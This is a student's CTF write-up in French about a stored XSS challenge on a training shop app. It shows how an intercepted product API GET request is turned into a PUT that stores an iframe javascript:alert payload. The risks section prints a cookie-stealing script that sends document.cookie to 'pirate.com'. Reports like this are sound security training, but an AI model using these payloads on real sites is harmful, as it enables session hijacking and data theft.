## XSS-only API
*(XSS – Niveau 3)*

---
## 1. Objectif du challenge
- Faire exécuter du JavaScript (XSS). ``<iframe src="javascript:alert(`xss`)">``
- Mais **uniquement via l’API** (pas en modifiant le HTML / pas via le front directement).

---

## 2. Raisonnement et démarche


### 2.1  Dans un premier temps je me suis renseigné qu'est ce qu'était une attaque “XSS API”

- Je me suis servi de plusieurs vidéos telles que :
	
	>https://www.youtube.com/watch?v=fbw_nkSlNco
	>https://www.youtube.com/watch?v=E47rY21gXSY
	
- J'ai compris alors qu'il fallait que j'envoie un message contenant un champ javascript 
	Exemple  ``<script> alert(payload); </script> ``.

### 2.2 Recherche dans la page des champs textes potentiellement non cryptés

- Je me suis orienté vers l'endroit où on peut poster des commentaires sous les produits
	![[Pasted image 20251218114750.png]]
	
- J'ai remarqué un produit qui pourrait être intéressant car son écriture se rapprochait d'une balise HTML 
	![[Pasted image 20251218114951.png]]
	
- J'ai alors essayé de publier un commentaire demander dans la consigne   ``<script> alert(payload); </script> ``.

	![[Pasted image 20251218115226.png]]
	![[Pasted image 20251218115353.png]]
	
- Je n'ai pas eu la validation du défi et je ne comprenais pas pourquoi via l'outil inspecteur 
	d'éléments.
	![[Pasted image 20251218115703.png]]
	
- Que le contenu était une string Je me suis dit alors qu'il fallait sortir de la balise ``<p>`` J'ai essayé 
	de fermer cette dernière en faisant tout simplement :
	```HTML
	</p> <script> ``<iframe src="javascript:alert(`xss`)">`` </script> <p>	
	```
	
	![[Pasted image 20251218120448.png]]
	
- J'ai vérifié via l'inspecteur d'éléments.
	
	![[Pasted image 20251218120645.png]]
	
- Et là encore dans une string je ne pouvais pas sortir de la balise ``<p></p>``.

### 2.3 Prise de conscience

- je ne savais pas pourquoi et un AER m'a dit qu'on pouvait utiliser un outil.
	Quand on clique sur l'emplacement de la string dans la balise ``<p></p>`` et qu'on fait un clic droit on peut voir le vrai contenu d'une page HTML.
	![[Pasted image 20251218121147.png]]
	
- Et qu'on clique modifiez au format HTML Cette div se transforme an:
	
 ```JSON
	<p _ngcontent-ng-c453532166="">&lt;/p&gt; &lt;script&gt; ``&lt;iframe 
	src="javascript:alert(`xss`)"&gt;`` &lt;/script&gt; &lt;p&gt;</p>
```
- 
	![[Pasted image 20251218121724.png]]
	
- J'ai pu alors apercevoir que cette page était alors insensible à l'injection XSS 
### 2.4 Nouvelle piste 

- J'ai ouvert alors le menu latéral
	![[Pasted image 20251218122538.png]]
	
- Je suis allé sur la section murs de photos.
	J'ai trouvé une photo intéressante.
	![[Pasted image 20251218143309.png]]
	
- Quand je passais ma souris je pouvais voir  Welcome to the Bee Haven[ (/#/bee-haven)🐝 (© ]()
	[evmrox)]() les caractères ``/#`` était présent Je me suis intéressé a ce que pouvait contenir la page HTML
	![[Pasted image 20251218143641.png]]
	
- J'ai remarqué que l'image avait une balise bel et bien image avec le titre qui était écrit. mais 
	aussi une 2nde div. 
	Cette dernière contenait la description je me suis dit Je pourrais peut-être sortir des div pour injecter du Javascript et réussir le défi.
	Mais avant de faire cela, j'ai quand même vérifié de modifier au format HTML pour voir si ces caractères spéciaux étaient cryptés.
	
	![[Pasted image 20251218144148.png]]
	
	![[Pasted image 20251218144233.png]]
	
- Remarquant que les caractères ne sont pas cryptés J'ai alors envoyé une photo avec une 
	description Qui contenait une div Javascript .
	![[Pasted image 20251218144506.png]]
	
- Remarquant que le défi n'était pas validé, je suis parti voir au niveau du HTML avec 
	l'inspection Mais à ma grande surprise les caractères spéciaux contenus dans mon texte étaient cryptés.
	
	![[Pasted image 20251218145023.png]]
	
	![[Pasted image 20251218145047.png]]
	
- Conclusion, je me suis dit que le mur de photos n'était pas l'endroit ou il faut attaquer.

### 2.5 La recherche d'un point d'attaque

- Ne sachant plus où attaquer j'ai demandé à un AER qui m'a orienté vers une requête GET 
	qu'il faudrait modifier en requête PUT au niveau des articles, de la boutique.
	![[Pasted image 20251218150125.png]]
	
- Je me suis mis alors à utiliser Burb suite pour analyser chaque requête lors d'un ajout d'un 
	produit
	![[Pasted image 20251218151255.png]]
	![[Pasted image 20251218151308.png]]
	![[Pasted image 20251218151325.png]]
	![[Pasted image 20251218151351.png]]
	![[Pasted image 20251218151402.png]]
	![[Pasted image 20251218151418.png]]
	![[Pasted image 20251218151446.png]]
	![[Pasted image 20251218151939.png]]
	
- Après avoir analysé toutes les requêtes, j'ai pu enlever celles qui étaient des requêtes POST
	Et toutes celles qui étaient des guettes. J'ai vu la réponse du serveur. 
	Si cette dernière était intéressante, j'allais les cibler.
	
	![[Pasted image 20251218153407.png]]
	![[Pasted image 20251218153452.png]]
	![[Pasted image 20251218153513.png]]
	![[Pasted image 20251218153525.png]]
	![[Pasted image 20251218153649.png]]

### 2.6 Piste d'attaque.

- Après avoir analysé la dernière requête à être envoyée :
	``GET /api/Products/1?d=Thu%20Dec%2018%202025 HTTP/2``
	la réponse du serveur a été très intéressante.
	Je me suis dit alors que je pouvais utiliser. la méthode option que j'avais vu dans une vidéo pour pouvoir voir le possible avec cette API.
	![[Pasted image 20251218154001.png]]
	
- Il mettait alors possible de faire ``GET,HEAD,PUT,PATCH,POST,DELETE``  Je me suis dit alors que 
	j'allais convertir cette requête en ``PUT`` comme conseillé via l'AER.
	Mais pour cela, j'ai remarqué qu'il manquait un ``Content-Type: application/json``
	J'allais alors l'ajouter ! 
	![[Pasted image 20251218154729.png]]
	
- Puis j'ai fait envoyer et la réponse a été.
	![[Pasted image 20251218155055.png]]
	
- La réponse fut claire. 
	 ``"error": {"message": "Unexpected end of JSON input", ...
	Ce message signifie qu'il attendait un body Dans le PUT.
	Je l'ai alors ajouté.
	![[Pasted image 20251218155654.png]]
	
- J'ai eu un 2nd problème Le Body ne correspondait pas à ce que le serveur attendait. 
	Alors je me suis dit qu'il fallait peut-être que je prenne L'ancien body que j'avais eu quand je faisais GET.
	Et que je le renvoie en étant modifié.
	![[Pasted image 20251218155838.png]]
	
- Le serveur n'a pas apprécié car j'ai laissé le`` Content-Type: application/json``.
	Je l'ai alors enlevé puis réessayée.
	![[Pasted image 20251218160003.png]]
	
- J'ai changé de méthode comme précisé via l'AER
	
	![[Pasted image 20251218160034.png]]
	
- J'ai copié tout le body de la réponse du serveur.
	
	![[Pasted image 20251218160132.png]]
	
- J'ai modifié partiellement le body de la requête
	
	![[Pasted image 20251218160207.png]]
	
- Avant d'envoyer la requête, j'ai encore épuré le body pour enlever tous les objets qui étaient 
	inutiles.
	
	![[Pasted image 20251218160412.png]]
- Et pour finir J'ai ajouté le ``Content-Type: application/json`` ,
	En dessous du mail.
	
	![[Pasted image 20251218161133.png]]
	
- Puis j'ai envoyer  
	
	![[Pasted image 20251218161241.png]]
	
- La réponse du serveur a positive en plus, j'ai remarqué que la description a changé, donc je suis 
	allé voir par la suite sur la boutique.
	![[Pasted image 20251218162103.png]]
	
- Le produit n'est plus en première ligne Mais je l'ai quand même trouvé avec``CTRF+F``
	![[Pasted image 20251218162157.png]]
	![[Pasted image 20251218162236.png]]
	
- J'ai regardé sa description et elle avait bel et bien changé. 
	Je me suis dit alors que je pouvais retenter l'injection. 
	![[Pasted image 20251218162550.png]]
	
- Mais la partie Juste après SRC Était noir. Je devais rajouter  :
	``"<iframe src=\"javascript:alert(`xss`)\">",`` 
	Puis j'ai envoyé la réponse.
	
	![[Pasted image 20251218163710.png]]
	
- La réponse du serveur a été positive.
	
	![[Pasted image 20251218163733.png]]
	
	
- Je pouvais voir quand j'appuyais sur le produit que j'avais modifié Un message d'alerte 
	s'afficher et j'ai obtenu le Flag.
	
	![[Pasted image 20251218163756.png]]
	![[Pasted image 20251218163811.png]]

---
## 3. Résolution du défi
### 3.1 Ajout d'un article dans le panier.
![[Pasted image 20251218165031.png]]
### 3.2 Interception de la roquette POST cible:
``GET /api/Products/xxxx?d=xxxxxx HTTP/2``

![[Pasted image 20251218165233.png]]
![[Pasted image 20251218165242.png]]

### 3.3  Voir la réponse serveur de cette requête 
![[Pasted image 20251218165355.png]]
### 3.4 Copier la réponse du body du serveur pour la mettre dans le body de la requête 

![[Pasted image 20251218165459.png]]

### 3.5 Enlever les choses inutiles du Body

![[Pasted image 20251218165606.png]]

### 3.6  Remplacer tout l'objet description par 
```JSON
"description":"<iframe src=\"javascript:alert(`xss`)\">",
```

![[Pasted image 20251218171208.png]]

### 3.8 Rajouter dans le Heder ``Content-Type: application/json`` en dessous du mail de l'utilisateur.

![[Pasted image 20251218170417.png]]

### 3.9 Modifier la méthode de la requête Méthode PUT

![[Pasted image 20251218170508.png]]

### 3.10 Appuyez sur envoyer / Send revenir dans la boutique 

![[Pasted image 20251218170000.png]]

### 3.8 Allez sur l'article qu'on a modifié. 
![[Pasted image 20251218171255.png]]
![[Pasted image 20251218171305.png]]
![[Pasted image 20251218163811.png]]


---
## 4 Outils utilisé

- [Burb suite]() pour intercepter les requêtes.
- [Inspecteur d'éléments]() intégrés dans les navigateurs.
- Internet :
	- 	>https://www.youtube.com/watch?v=fbw_nkSlNco
	-           https://www.youtube.com/watch?v=E47rY21gXSY
	
- 
---

## 5  Vulnérabilité exploitée

Une API qui permet de réécrire la base de données 
Mais aussi La possibilité d'exécuter. Du javascript sur la page HTML. 
Cette dernière non protégée aucun n'encodage sur la description des articles : `<` en `&lt;`

---

## 6. Conséquences / risques
-  Injection de scripts javascript malveillants sur une page HTML visible pour tous les utilisateurs. S'exécutant en un seul clic
- Possibilité de traquer les utilisateurs
- Envoi de données sensibles, exemples scripts 
```HTML
<script>document.location='https://pirate.com/steal?cookie='+document.cookie</script>

```
- Risque très élevé !

---

## 7. Améliorations et remédiations

### Correctifs techniques

- Verrouiller toutes les API sensibles capables de modifier une DB.
- Surveiller de très près Les API connectées à la base de données.
- Stockez et prévenir toutes les requêtes suspectes aux administrateurs.
- Mettre un n'encodage  sur toutes les champs textes.
